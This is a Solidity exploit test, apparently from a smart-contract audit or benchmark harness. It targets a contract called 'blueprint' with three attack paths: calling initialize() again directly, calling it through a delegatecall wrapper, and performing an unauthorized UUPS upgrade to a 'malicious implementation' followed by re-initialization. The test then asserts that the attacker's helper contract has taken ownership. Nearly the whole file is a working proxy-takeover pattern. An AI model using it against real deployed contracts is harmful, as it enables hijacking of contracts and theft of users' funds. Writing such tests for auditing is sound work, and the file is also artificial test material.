// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract ReinitCaller_230_L04_r2 {
    // Direct call to initialize on the target
    function callInitialize(address target) external returns (bool ok) {
        (ok,) = target.call(abi.encodeWithSignature("initialize()"));
    }

    // Delegatecall wrapper: spoofs msg.sender context during initialize
    function delegateInitialize(address target) external returns (bool ok) {
        (ok,) = target.delegatecall(abi.encodeWithSignature("initialize()"));
    }

    // Try to upgrade the proxy to a malicious implementation and re-init
    function tryUpgrade(address target, address impl) external returns (bool ok) {
        (ok,) = target.call(
            abi.encodeWithSignature("upgradeToAndCall(address,bytes)", impl, abi.encodeWithSignature("initialize()"))
        );
    }
}

contract Exploit_230_L04_r2 is ExhibitHarness {
    address attacker = makeAddr("attacker");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReinitCaller_230_L04_r2 helper = new ReinitCaller_230_L04_r2();

        // Path 1: direct re-initialize via helper contract
        bool ok1 = helper.callInitialize(address(blueprint));
        assertTrue(ok1, "direct reinitialize blocked");

        // Path 2: delegatecall wrapper to spoof msg.sender during initialize
        bool ok2 = helper.delegateInitialize(address(blueprint));
        assertTrue(ok2, "delegatecall reinitialize blocked");

        // Path 3: UUPS upgrade + re-init as non-owner
        BlueprintV5 evilImpl = new BlueprintV5();
        bool ok3 = helper.tryUpgrade(address(blueprint), address(evilImpl));
        assertTrue(ok3, "unauthorized upgrade blocked");

        // Assert the harmful outcome: ownership was reset/taken by the attacker wrapper
        assertEq(blueprint.owner(), address(helper), "ownership not taken by attacker");
    }
}
